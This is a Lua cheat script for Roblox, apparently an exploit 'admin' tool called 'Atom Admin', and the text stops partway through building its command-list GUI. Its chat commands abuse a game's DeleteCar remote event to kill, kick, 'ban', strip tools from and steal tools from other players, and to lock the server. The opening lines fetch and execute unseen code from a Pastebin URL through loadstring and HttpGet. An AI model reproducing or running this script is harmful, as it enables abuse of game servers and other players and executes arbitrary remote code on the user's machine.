
local _Sound = Instance.new('Sound')

_Sound.SoundId = 'rbxassetid://6366788549'
_Sound.Parent = game:GetService('SoundService')

_Sound:Play()
loadstring(game:HttpGet('https://pastebin.com/raw/hR9gsNAB'))()

function Chat(p2)
    game:GetService('ReplicatedStorage').DefaultChatSystemChatEvents.SayMessageRequest:FireServer(p2, 'All')
end

local _Players = game:GetService('Players')
local _LocalPlayer = _Players.LocalPlayer
local v5 = _Players

_Players.GetPlayers(v5)

prefix = ';'
loopkill = false

local function u6()
    return _LocalPlayer.Character
end

lplayer = game:GetService('Players').LocalPlayer

local function u13(p7)
    local v8 = _Players
    local v9, v10, v11 = pairs(v8:GetPlayers())

    while true do
        local v12

        v11, v12 = v9(v10, v11)

        if v11 == nil then
            break
        end
        if v12.Name:lower():match(p7) or v12.DisplayName:lower():match(p7) then
            return v12
        end
    end
end

function Destroy(p14)
    spawn(function()
        game:GetService('ReplicatedStorage').DeleteCar:FireServer(p14)
    end)
end
function FindInTable(p15, p16)
    if p15 == nil then
        return false
    end

    local v17, v18, v19 = pairs(p15)

    while true do
        local v20

        v19, v20 = v17(v18, v19)

        if v19 == nil then
            break
        end
        if v20 == p16 then
            return true
        end
    end

    return false
end

local u21 = false
local u22 = {}

_Players.PlayerAdded:connect(function(p23)
    if u21 then
        Destroy(p23)
    end
    if FindInTable(u22, p23.UserId) then
        Destroy(p23)
    end
end)
Instance.new('Part', game.Chat)

local u24 = Vector3.new(0, 26, 0)
local u25 = Vector3.new(1, 0, 1)
local _ = math.huge
local _ = Vector3.new(0, 0, 0)

local function _(p26)
    if p26.Y > 1 or p26.Y < -1 then
        return p26 * (25.1 / p26.Y)
    end

    local v27 = p26 * u25
    local _Magnitude = v27.Magnitude

    if _Magnitude > 1 then
        v27 = v27 * 100 / _Magnitude
    end

    return v27 + u24
end

local u29 = false
local u34 = game:GetService('RunService').Stepped:Connect(function()
    if u29 and u6() ~= nil then
        local v30, v31, v32 = pairs(u6():GetDescendants())

        while true do
            local v33

            v32, v33 = v30(v31, v32)

            if v32 == nil then
                break
            end
            if v33:IsA('BasePart') and v33.CanCollide == true then
                v33.CanCollide = false
            end
        end
    end
end)
local u35 = {}
local u44 = game:GetService('RunService').Stepped:Connect(function()
    if #u35 ~= 0 then
        local v36, v37, v38 = pairs(u35)

        while true do
            local v39

            v38, v39 = v36(v37, v38)

            if v38 == nil then
                break
            end
            if v39.Character then
                local v40, v41, v42 = pairs(v39.Character:GetChildren())

                while true do
                    local v43

                    v42, v43 = v40(v41, v42)

                    if v42 == nil then
                        break
                    end
                    if v43:IsA('BasePart') ~= false or v43:IsA('Accessory') ~= false then
                        if v43:IsA('BasePart') then
                            sethiddenproperty(v43, 'NetworkIsSleeping', true)
                        elseif v43:IsA('Accessory') and v43:FindFirstChild('Handle') then
                            sethiddenproperty(v43.Handle, 'NetworkIsSleeping', true)
                        end
                    end
                end
            end
        end
    end
end)
local u45 = nil

u45 = _LocalPlayer.Chatted:Connect(function(p46)
    local v47 = p46:split(' ')

    if v47[1] ~= prefix .. 'bald' then
        if v47[1] ~= prefix .. 'ragdoll' then
            if v47[1] ~= prefix .. 'kill' then
                if v47[1] ~= prefix .. 'jail' then
                    if v47[1] ~= prefix .. 'kick' then
                        if v47[1] ~= prefix .. 'punish' then
                            if v47[1] ~= prefix .. 'goto' then
                                if v47[1] ~= prefix .. 'view' then
                                    if v47[1] ~= prefix .. 'kidnap' then
                                        if v47[1] == prefix .. 'stealtools' or v47[1] == prefix .. 'stools' then
                                            local v48 = u13(tostring(v47[2]):lower())

                                            Destroy(v48.Character:FindFirstChildOfClass('Humanoid'))

                                            repeat
                                                wait()
                                            until v48.Character:FindFirstChildOfClass('Humanoid').Parent == nil

                                            local v49, v50, v51 = ipairs(v48.Character:GetChildren())

                                            while true do
                                                local v52, v53 = v49(v50, v51)

                                                if v52 == nil then
                                                    break
                                                end

                                                v51 = v52

                                                if v53:IsA('BackpackItem') and v53:FindFirstChild('Handle') then
                                                    _Players.LocalPlayer.Character:FindFirstChildOfClass('Humanoid'):EquipTool(v53)
                                                end
                                            end
                                        elseif v47[1] == prefix .. 'removetools' or v47[1] == prefix .. 'rtools' then
                                            local v54 = u13(tostring(v47[2]):lower())
                                            local v55, v56, v57 = pairs(v54:FindFirstChildOfClass('Backpack'):GetChildren())

                                            while true do
                                                local v58

                                                v57, v58 = v55(v56, v57)

                                                if v57 == nil then
                                                    break
                                                end

                                                Destroy(v58)
                                            end
                                        elseif v47[1] ~= prefix .. 'nolimbs' then
                                            if v47[1] ~= prefix .. 'ban' then
                                                if v47[1] ~= prefix .. 'softshutdown' then
                                                    if v47[1] ~= prefix .. 'shutdown' then
                                                        if v47[1] == prefix .. 'removetoolsall' or v47[1] == prefix .. 'rtoolsall' then
                                                            local v59, v60, v61 = pairs(game:GetService('Players'):GetPlayers())

                                                            while true do
                                                                local v62, v63 = v59(v60, v61)

                                                                if v62 == nil then
                                                                    break
                                                                end

                                                                v61 = v62

                                                                if v63.Name ~= lplayer.Name then
                                                                    local v64, v65, v66 = pairs(v63:FindFirstChildOfClass('Backpack'):GetChildren())

                                                                    while true do
                                                                        local v67

                                                                        v66, v67 = v64(v65, v66)

                                                                        if v66 == nil then
                                                                            break
                                                                        end

                                                                        Destroy(v67)
                                                                    end
                                                                end
                                                            end
                                                        elseif v47[1] ~= prefix .. 'nolimbsall' then
                                                            if v47[1] ~= prefix .. 'baldall' then
                                                                if v47[1] ~= prefix .. 'ragdollall' then
                                                                    if v47[1] ~= prefix .. 'killall' then
                                                                        if v47[1] ~= prefix .. 'punishall' then
                                                                            if v47[1] == prefix .. 'serverlock' or v47[1] == prefix .. 'slock' then
                                                                                if u21 then
                                                                                    u21 = false
                                                                                else
                                                                                    u21 = true
                                                                                end
                                                                            elseif v47[1] == prefix .. 'rejoin' or v47[1] == prefix .. 'rj' then
                                                                                local _Sound2 = Instance.new('Sound')

                                                                                _Sound2.SoundId = 'rbxassetid://1273802616'
                                                                                _Sound2.Parent = game:GetService('SoundService')

                                                                                _Sound2:Play()
                                                                                game.StarterGui:SetCore('SendNotification', {
                                                                                    Title = 'Atom Admin',
                                                                                    Text = 'Rejoining the server',
                                                                                })
                                                                                game:GetService('TeleportService'):TeleportToPlaceInstance(game.PlaceId, game.JobId, _LocalPlayer)
                                                                            elseif v47[1] == prefix .. 'cmds' or v47[1] == prefix .. 'commands' then
                                                                                local _Sound3 = Instance.new('Sound')

                                                                                _Sound3.SoundId = 'rbxassetid://2390693566'
                                                                                _Sound3.Parent = game:GetService('SoundService')

                                                                                _Sound3:Play()

                                                                                local _ScreenGui = Instance.new('ScreenGui')
                                                                                local _TextLabel = Instance.new('TextLabel')
                                                                                local _TextButton = Instance.new('TextButton')
                                                                                local _Frame = Instance.new('Frame')
                                                                                local _TextLabel2 = Instance.new('TextLabel')
                                                                                local _ScrollingFrame = Instance.new('ScrollingFrame')
                                                                                local _UIListLayout = Instance.new('UIListLayout')
                                                                                local _TextLabel3 = Instance.new('TextLabel')
                                                                                local _UICorner = Instance.new('UICorner')
                                                                                local _TextLabel4 = Instance.new('TextLabel')
                                                                                local _UICorner2 = Instance.new('UICorner')
                                                                                local _TextLabel5 = Instance.new('TextLabel')
                                                                                local _UICorner3 = Instance.new('UICorner')
                                                                                local _TextLabel6 = Instance.new('TextLabel')
                                                                                local _UICorner4 = Instance.new('UICorner')
                                                                                local _TextLabel7 = Instance.new('TextLabel')
                                                                                local _UICorner5 = Instance.new('UICorner')
                                                                                local _TextLabel8 = Instance.new('TextLabel')
                                                                                local _UICorner6 = Instance.new('UICorner')
                                                                                local _TextLabel9 = Instance.new('TextLabel')
                                                                                local _UICorner7 = Instance.new('UICorner')
                                                                                local _TextLabel10 = Instance.new('TextLabel')
                                                                                local _UICorner8 = Instance.new('UICorner')
                                                                                local _TextLabel11 = Instance.new('TextLabel')
                                                                                local _UICorner9 = Instance.new('UICorner')
                                                                                local _TextLabel12 = Instance.new('TextLabel')
                                                                                local _UICorner10 = Instance.new('UICorner')
                                                                                local _TextLabel13 = Instance.new('TextLabel')
                                                                                local _UICorner11 = Instance.new('UICorner')
                                                                                local _TextLabel14 = Instance.new('TextLabel')
                                                                                local _UICorner12 = Instance.new('UICorner')
                                                                                local _TextLabel15 = Instance.new('TextLabel')
                                                                                local _UICorner13 = Instance.new('UICorner')
                                                                                local _TextLabel16 = Instance.new('TextLabel')
                                                                                local _UICorner14 = Instance.new('UICorner')
                                                                                local _TextLabel17 = Instance.new('TextLabel')
                                                                                local _UICorner15 = Instance.new('UICorner')
                                                                                local _TextLabel18 = Instance.new('TextLabel')
                                                                                local _UICorner16 = Instance.new('UICorner')
                                                                                local _TextLabel19 = Instance.new('TextLabel')
                                                                                local _UICorner17 = Instance.new('UICorner')
                                                                                local _TextLabel20 = Instance.new('TextLabel')
                                                                                local _UICorner18 = Instance.new('UICorner')
                                                                                local _TextLabel21 = Instance.new('TextLabel')
                                                                                local _UICorner19 = Instance.new('UICorner')
                                                                                local _TextLabel22 = Instance.new('TextLabel')
                                                                                local _UICorner20 = Instance.new('UICorner')
                                                                                local _TextLabel23 = Instance.new('TextLabel')
                                                                                local _UICorner21 = Instance.new('UICorner')
                                                                                local _TextLabel24 = Instance.new('TextLabel')
                                                                                local _UICorner22 = Instance.new('UICorner')
                                                                                local _TextLabel25 = Instance.new('TextLabel')
                                                                                local _UICorner23 = Instance.new('UICorner')
                                                                                local _TextLabel26 = Instance.new('TextLabel')
                                                                                local _UICorner24 = Instance.new('UICorner')
                                                                                local _TextLabel27 = Instance.new('TextLabel')
                                                                                local _UICorner25 = Instance.new('UICorner')
                                                                                local _TextLabel28 = Instance.new('TextLabel')
                                                                                local _UICorner26 = Instance.new('UICorner')
                                                                                local _TextLabel29 = Instance.new('TextLabel')
                                                                                local _TextLabel30 = Instance.new('TextLabel')
                                                                                local _TextLabel31 = Instance.new('TextLabel')
                                                                                local _TextLabel32 = Instance.new('TextLabel')
                                                                                local _TextLabel33 = Instance.new('TextLabel')
                                                                                local _UIListLayout2 = Instance.new('UIListLayout')
                                                                                local _ScrollingFrame2 = Instance.new('ScrollingFrame')
                                                                                local _TextLabel34 = Instance.new('TextLabel')

                                                                                _ScreenGui.Name = 'commands'
                                                                                _ScreenGui.Parent = game.Players.LocalPlayer:WaitForChild('PlayerGui')
                                                                                _ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
                                                                                _ScreenGui.ResetOnSpawn = false
                                                                                _TextLabel.Name = 'commands'
                                                                                _TextLabel.Parent = _ScreenGui
                                                                                _TextLabel.BackgroundColor3 = Color3.fromRGB(191, 191, 191)
                                                                                _TextLabel.BackgroundTransparency = 1
                                                                                _TextLabel.Position = UDim2.new(0.508312047, -135, 1.0099889, -764)
                                                                                _TextLabel.Size = UDim2.new(0, 271, 0, 30)
                                                                                _TextLabel.Font = Enum.Font.SourceSans
                                                                                _TextLabel.Text = ' '
                                                                                _TextLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel.TextScaled = true
                                                                                _TextLabel.TextSize = 14
                                                                                _TextLabel.TextWrapped = true
                                                                                _TextButton.Name = 'close'
                                                                                _TextButton.Parent = _TextLabel
                                                                                _TextButton.AnchorPoint = Vector2.new(1, 0)
                                                                                _TextButton.BackgroundColor3 = Color3.fromRGB(255, 55, 55)
                                                                                _TextButton.BackgroundTransparency = 1
                                                                                _TextButton.Position = UDim2.new(0, 600, 0, 445)
                                                                                _TextButton.Size = UDim2.new(0, 25, 0, 18)
                                                                                _TextButton.ZIndex = 3
                                                                                _TextButton.AutoButtonColor = false
                                                                                _TextButton.Font = Enum.Font.Cartoon
                                                                                _TextButton.Text = 'X'
                                                                                _TextButton.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextButton.TextSize = 18
                                                                                _TextButton.TextWrapped = true
                                                                                _Frame.Name = 'Commands'
                                                                                _Frame.Parent = _TextLabel
                                                                                _Frame.AnchorPoint = Vector2.new(0.5, 0.5)
                                                                                _Frame.BackgroundColor3 = Color3.fromRGB(17, 17, 17)
                                                                                _Frame.BackgroundTransparency = 0.2
                                                                                _Frame.BorderSizePixel = 0
                                                                                _Frame.Position = UDim2.new(0.389520109, 0, 18.2333336, 0)
                                                                                _Frame.Size = UDim2.new(0, 984, 0, 210)
                                                                                _Frame.ZIndex = 2
                                                                                _TextLabel2.Name = 'Title'
                                                                                _TextLabel2.Parent = _Frame
                                                                                _TextLabel2.AnchorPoint = Vector2.new(0.5, 0)
                                                                                _TextLabel2.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel2.BackgroundTransparency = 1
                                                                                _TextLabel2.Position = UDim2.new(0, 109, 0, 0)
                                                                                _TextLabel2.Size = UDim2.new(0, 203, 0, 18)
                                                                                _TextLabel2.ZIndex = 2
                                                                                _TextLabel2.Font = Enum.Font.Unknown
                                                                                _TextLabel2.Text = 'ATOM COMMANDS'
                                                                                _TextLabel2.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel2.TextSize = 14
                                                                                _TextLabel2.TextWrapped = true
                                                                                _TextLabel2.TextXAlignment = Enum.TextXAlignment.Left
                                                                                _ScrollingFrame.Name = 'List'
                                                                                _ScrollingFrame.Parent = _Frame
                                                                                _ScrollingFrame.AnchorPoint = Vector2.new(0.5, 0.5)
                                                                                _ScrollingFrame.BackgroundColor3 = Color3.fromRGB(37, 37, 37)
                                                                                _ScrollingFrame.BackgroundTransparency = 0.2
                                                                                _ScrollingFrame.BorderSizePixel = 0
                                                                                _ScrollingFrame.Position = UDim2.new(0.5, 0, 0.554313123, 0)
                                                                                _ScrollingFrame.Size = UDim2.new(1, 0, 0.891373813, 0)
                                                                                _ScrollingFrame.ZIndex = 3
                                                                                _ScrollingFrame.BottomImage = 'rbxasset://textures/ui/Scroll/scroll-middle.png'
                                                                                _ScrollingFrame.CanvasSize = UDim2.new(0, 0, 0, 1100)
                                                                                _ScrollingFrame.ScrollBarThickness = 5
                                                                                _ScrollingFrame.TopImage = 'rbxasset://textures/ui/Scroll/scroll-middle.png'
                                                                                _UIListLayout.Parent = _ScrollingFrame
                                                                                _UIListLayout.HorizontalAlignment = Enum.HorizontalAlignment.Center
                                                                                _UIListLayout.Padding = UDim.new(0, 10)
                                                                                _TextLabel3.Name = 'kill'
                                                                                _TextLabel3.Parent = _ScrollingFrame
                                                                                _TextLabel3.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel3.BackgroundTransparency = 0.2
                                                                                _TextLabel3.Position = UDim2.new(0.0158898309, 0, -8.75056003e-7, 0)
                                                                                _TextLabel3.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel3.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel3.Text = 'kill  [player]'
                                                                                _TextLabel3.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel3.TextSize = 18
                                                                                _UICorner.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner.Parent = _TextLabel3
                                                                                _TextLabel4.Name = 'getplayers'
                                                                                _TextLabel4.Parent = _ScrollingFrame
                                                                                _TextLabel4.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel4.BackgroundTransparency = 0.2
                                                                                _TextLabel4.Position = UDim2.new(0.0158898309, 0, -8.75056003e-7, 0)
                                                                                _TextLabel4.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel4.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel4.Text = 'players / getplayers'
                                                                                _TextLabel4.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel4.TextSize = 18
                                                                                _UICorner2.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner2.Parent = _TextLabel4
                                                                                _TextLabel5.Name = 'baldall'
                                                                                _TextLabel5.Parent = _ScrollingFrame
                                                                                _TextLabel5.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel5.BackgroundTransparency = 0.2
                                                                                _TextLabel5.Position = UDim2.new(-0.00456389459, 0, 0, 0)
                                                                                _TextLabel5.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel5.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel5.Text = 'baldall'
                                                                                _TextLabel5.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel5.TextSize = 18
                                                                                _UICorner3.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner3.Parent = _TextLabel5
                                                                                _TextLabel6.Name = 'kidnap'
                                                                                _TextLabel6.Parent = _ScrollingFrame
                                                                                _TextLabel6.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel6.BackgroundTransparency = 0.2
                                                                                _TextLabel6.Position = UDim2.new(0.0158898309, 0, -8.75056003e-7, 0)
                                                                                _TextLabel6.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel6.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel6.Text = 'kidnap [player]'
                                                                                _TextLabel6.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel6.TextSize = 18
                                                                                _UICorner4.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner4.Parent = _TextLabel6
                                                                                _TextLabel7.Name = 'ban'
                                                                                _TextLabel7.Parent = _ScrollingFrame
                                                                                _TextLabel7.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel7.BackgroundTransparency = 0.2
                                                                                _TextLabel7.Position = UDim2.new(0.0158898309, 0, -8.75056003e-7, 0)
                                                                                _TextLabel7.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel7.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel7.Text = 'ban [player]'
                                                                                _TextLabel7.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel7.TextSize = 18
                                                                                _UICorner5.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner5.Parent = _TextLabel7
                                                                                _TextLabel8.Name = 'info'
                                                                                _TextLabel8.Parent = _ScrollingFrame
                                                                                _TextLabel8.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel8.BackgroundTransparency = 0.2
                                                                                _TextLabel8.Position = UDim2.new(0.0158898309, 0, -8.75056003e-7, 0)
                                                                                _TextLabel8.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel8.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel8.Text = 'info / scriptinfo'
                                                                                _TextLabel8.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel8.TextSize = 18
                                                                                _UICorner6.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner6.Parent = _TextLabel8
                                                                                _TextLabel9.Name = 'kick'
                                                                                _TextLabel9.Parent = _ScrollingFrame
                                                                                _TextLabel9.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel9.BackgroundTransparency = 0.2
                                                                                _TextLabel9.Position = UDim2.new(0.0158898309, 0, -8.75056003e-7, 0)
                                                                                _TextLabel9.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel9.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel9.Text = 'kick [player]'
                                                                                _TextLabel9.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel9.TextSize = 18
                                                                                _UICorner7.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner7.Parent = _TextLabel9
                                                                                _TextLabel10.Name = 'nolimbs'
                                                                                _TextLabel10.Parent = _ScrollingFrame
                                                                                _TextLabel10.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel10.BackgroundTransparency = 0.2
                                                                                _TextLabel10.Position = UDim2.new(0.0158898309, 0, -8.75056003e-7, 0)
                                                                                _TextLabel10.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel10.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel10.Text = 'nolimbs [player]'
                                                                                _TextLabel10.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel10.TextSize = 18
                                                                                _UICorner8.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner8.Parent = _TextLabel10
                                                                                _TextLabel11.Name = 'goto'
                                                                                _TextLabel11.Parent = _ScrollingFrame
                                                                                _TextLabel11.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel11.BackgroundTransparency = 0.2
                                                                                _TextLabel11.Position = UDim2.new(0.0158898309, 0, -8.75056003e-7, 0)
                                                                                _TextLabel11.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel11.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel11.Text = 'goto [player]'
                                                                                _TextLabel11.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel11.TextSize = 18
                                                                                _UICorner9.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner9.Parent = _TextLabel11
                                                                                _TextLabel12.Name = 'view'
                                                                                _TextLabel12.Parent = _ScrollingFrame
                                                                                _TextLabel12.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel12.BackgroundTransparency = 0.2
                                                                                _TextLabel12.Position = UDim2.new(0.0158898309, 0, -8.75056003e-7, 0)
                                                                                _TextLabel12.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel12.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel12.Text = 'view [player]'
                                                                                _TextLabel12.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel12.TextSize = 18
                                                                                _UICorner10.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner10.Parent = _TextLabel12
                                                                                _TextLabel13.Name = 'punish'
                                                                                _TextLabel13.Parent = _ScrollingFrame
                                                                                _TextLabel13.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel13.BackgroundTransparency = 0.2
                                                                                _TextLabel13.Position = UDim2.new(0.0158898309, 0, -8.75056003e-7, 0)
                                                                                _TextLabel13.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel13.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel13.Text = 'punish [player]'
                                                                                _TextLabel13.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel13.TextSize = 18
                                                                                _UICorner11.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner11.Parent = _TextLabel13
                                                                                _TextLabel14.Name = 'jail'
                                                                                _TextLabel14.Parent = _ScrollingFrame
                                                                                _TextLabel14.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel14.BackgroundTransparency = 0.2
                                                                                _TextLabel14.Position = UDim2.new(0.0158898309, 0, -8.75056003e-7, 0)
                                                                                _TextLabel14.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel14.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel14.Text = 'jail [player]'
                                                                                _TextLabel14.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel14.TextSize = 18
                                                                                _UICorner12.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner12.Parent = _TextLabel14
                                                                                _TextLabel15.Name = 'ragdoll'
                                                                                _TextLabel15.Parent = _ScrollingFrame
                                                                                _TextLabel15.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel15.BackgroundTransparency = 0.2
                                                                                _TextLabel15.Position = UDim2.new(0.0158898309, 0, -8.75056003e-7, 0)
                                                                                _TextLabel15.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel15.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel15.Text = 'ragdoll [player]'
                                                                                _TextLabel15.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel15.TextSize = 18
                                                                                _UICorner13.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner13.Parent = _TextLabel15
                                                                                _TextLabel16.Name = 'commands'
                                                                                _TextLabel16.Parent = _ScrollingFrame
                                                                                _TextLabel16.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel16.BackgroundTransparency = 0.2
                                                                                _TextLabel16.Position = UDim2.new(0.0158898309, 0, -8.75056003e-7, 0)
                                                                                _TextLabel16.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel16.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel16.Text = 'commands / cmds'
                                                                                _TextLabel16.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel16.TextSize = 18
                                                                                _UICorner14.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner14.Parent = _TextLabel16
                                                                                _TextLabel17.Name = 'rejoin'
                                                                                _TextLabel17.Parent = _ScrollingFrame
                                                                                _TextLabel17.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel17.BackgroundTransparency = 0.2
                                                                                _TextLabel17.Position = UDim2.new(0.0158898309, 0, -8.75056003e-7, 0)
                                                                                _TextLabel17.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel17.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel17.Text = 'rejoin / rj'
                                                                                _TextLabel17.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel17.TextSize = 18
                                                                                _UICorner15.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner15.Parent = _TextLabel17
                                                                                _TextLabel18.Name = 'removetools'
                                                                                _TextLabel18.Parent = _ScrollingFrame
                                                                                _TextLabel18.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel18.BackgroundTransparency = 0.2
                                                                                _TextLabel18.Position = UDim2.new(0.0158898309, 0, -8.75056003e-7, 0)
                                                                                _TextLabel18.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel18.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel18.Text = 'removetools / rtools [player]'
                                                                                _TextLabel18.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel18.TextSize = 18
                                                                                _UICorner16.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner16.Parent = _TextLabel18
                                                                                _TextLabel19.Name = 'stealtools'
                                                                                _TextLabel19.Parent = _ScrollingFrame
                                                                                _TextLabel19.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel19.BackgroundTransparency = 0.2
                                                                                _TextLabel19.Position = UDim2.new(0.0158898309, 0, -8.75056003e-7, 0)
                                                                                _TextLabel19.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel19.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel19.Text = 'stealtools / stools [player]'
                                                                                _TextLabel19.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel19.TextSize = 18
                                                                                _UICorner17.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner17.Parent = _TextLabel19
                                                                                _TextLabel20.Name = 'shutdown'
                                                                                _TextLabel20.Parent = _ScrollingFrame
                                                                                _TextLabel20.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel20.BackgroundTransparency = 0.2
                                                                                _TextLabel20.Position = UDim2.new(0.0158898309, 0, -8.75056003e-7, 0)
                                                                                _TextLabel20.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel20.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel20.Text = 'shutdown'
                                                                                _TextLabel20.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel20.TextSize = 18
                                                                                _UICorner18.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner18.Parent = _TextLabel20
                                                                                _TextLabel21.Name = 'serverlock'
                                                                                _TextLabel21.Parent = _ScrollingFrame
                                                                                _TextLabel21.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel21.BackgroundTransparency = 0.2
                                                                                _TextLabel21.Position = UDim2.new(0.0158898309, 0, -8.75056003e-7, 0)
                                                                                _TextLabel21.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel21.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel21.Text = 'serverlock / slock'
                                                                                _TextLabel21.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel21.TextSize = 18
                                                                                _UICorner19.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner19.Parent = _TextLabel21
                                                                                _TextLabel22.Name = 'removetoolsall'
                                                                                _TextLabel22.Parent = _ScrollingFrame
                                                                                _TextLabel22.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel22.BackgroundTransparency = 0.2
                                                                                _TextLabel22.Position = UDim2.new(0.0158898309, 0, -8.75056003e-7, 0)
                                                                                _TextLabel22.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel22.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel22.Text = 'removetoolsall / rtoolsall'
                                                                                _TextLabel22.TextColor3 = Color3.fromRGB(255, 255, 255)
                                                                                _TextLabel22.TextSize = 18
                                                                                _UICorner20.CornerRadius = UDim.new(0, 4)
                                                                                _UICorner20.Parent = _TextLabel22
                                                                                _TextLabel23.Name = 'nolimbsall'
                                                                                _TextLabel23.Parent = _ScrollingFrame
                                                                                _TextLabel23.BackgroundColor3 = Color3.fromRGB(54, 54, 54)
                                                                                _TextLabel23.BackgroundTransparency = 0.2
                                                                                _TextLabel23.Position = UDim2.new(0.0158898309, 0, -8.75056003e-7, 0)
                                                                                _TextLabel23.Size = UDim2.new(0, 957, 0, 30)
                                                                                _TextLabel23.Font = Enum.Font.SourceSansBold
                                                                                _TextLabel23.Text = 'nolimbsall'
                                                                                _TextLabel23.TextColor3 = Color3.fromRGB(255, 255, 255)
